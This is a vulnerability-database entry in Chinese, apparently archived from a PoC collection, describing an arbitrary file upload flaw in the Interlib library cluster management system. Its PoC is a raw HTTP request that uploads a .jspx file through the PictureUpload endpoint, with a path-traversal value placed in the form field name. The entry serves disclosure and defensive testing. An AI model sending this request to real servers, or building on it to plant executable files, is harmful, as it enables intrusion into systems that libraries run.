---
title: Interlib图书馆集群管理系统 PictureUpload 任意文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: ''
product: Interlib图书馆集群管理系统
published: '2025-06-12'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/0636c21b-954c-4d5a-8876-cd59e40c6f2b
biupoc_url: https://poc.biu.life/ti/sdCh5bs3Faew4UZLFxlsZd5kiD8fcTWu69q2x6D5UMGgTfE3Av0te3wKWKInJX25Qe7ayDzwcKzU0N9LrcGoov24AwEGj8lATCbBx25LRvb5BccKT_JS2nG4f9StvKFYSP1lrrc
references:
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://blog.csdn.net/qq_40550150/article/details/137060944
- https://zone.ci/aliyun/ali_nonvd/243878.html
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-58569
- https://security.bnu.edu.cn/ldgg/119819.html
- https://www.interlib.com.cn/tcweb/information/746
- https://peiqi.wgpsec.org/wiki/webapp/%E5%9B%BE%E5%88%9B%E8%BD%AF%E4%BB%B6/%E5%9B%BE%E5%88%9B%E8%BD%AF%E4%BB%B6%20%E5%9B%BE%E4%B9%A6%E9%A6%86%E7%AB%99%E7%BE%A4%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
---

# Interlib图书馆集群管理系统 PictureUpload 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/sdCh5bs3Faew4UZLFxlsZd5kiD8fcTWu69q2x6D5UMGgTfE3Av0te3wKWKInJX25Qe7ayDzwcKzU0N9LrcGoov24AwEGj8lATCbBx25LRvb5BccKT_JS2nG4f9StvKFYSP1lrrc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：Interlib图书馆集群管理系统
- **收录日期**：2025-06-12
- **PoC 状态**：Public

## 描述

文件上传漏洞发生在应用程序允许用户上传文件的功能中，如果上传功能未能正确地验证和限制上传文件的类型和内容，攻击者可能利用此漏洞上传恶意文件，如包含可执行代码的脚本文件，从而在服务器上执行任意命令，控制或破坏系统。

## PoC

```http
POST /inerlib/loan/PictureUpload HTTP/1.1
Host: {{Hostname}}
Accept: application/json
Accept-Encoding: gzip
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9
Connection: keep-alive
Content-Length: 160
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary
User-Agent: MyUploadClient/1.0

------WebKitFormBoundary
Content-Disposition: form-data; name="/../123"; filename="1.jspx"
Content-Type: application/html

123
------WebKitFormBoundary--
```

独立文件：[`pocs/2025/2025_interlib图书馆集群管理系统-pictureupload-任意文件上传漏洞.http`](../../pocs/2025/2025_interlib图书馆集群管理系统-pictureupload-任意文件上传漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/0636c21b-954c-4d5a-8876-cd59e40c6f2b
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://blog.csdn.net/qq_40550150/article/details/137060944
- https://zone.ci/aliyun/ali_nonvd/243878.html
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-58569
- https://security.bnu.edu.cn/ldgg/119819.html
- https://www.interlib.com.cn/tcweb/information/746
- https://peiqi.wgpsec.org/wiki/webapp/%E5%9B%BE%E5%88%9B%E8%BD%AF%E4%BB%B6/%E5%9B%BE%E5%88%9B%E8%BD%AF%E4%BB%B6%20%E5%9B%BE%E4%B9%A6%E9%A6%86%E7%AB%99%E7%BE%A4%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
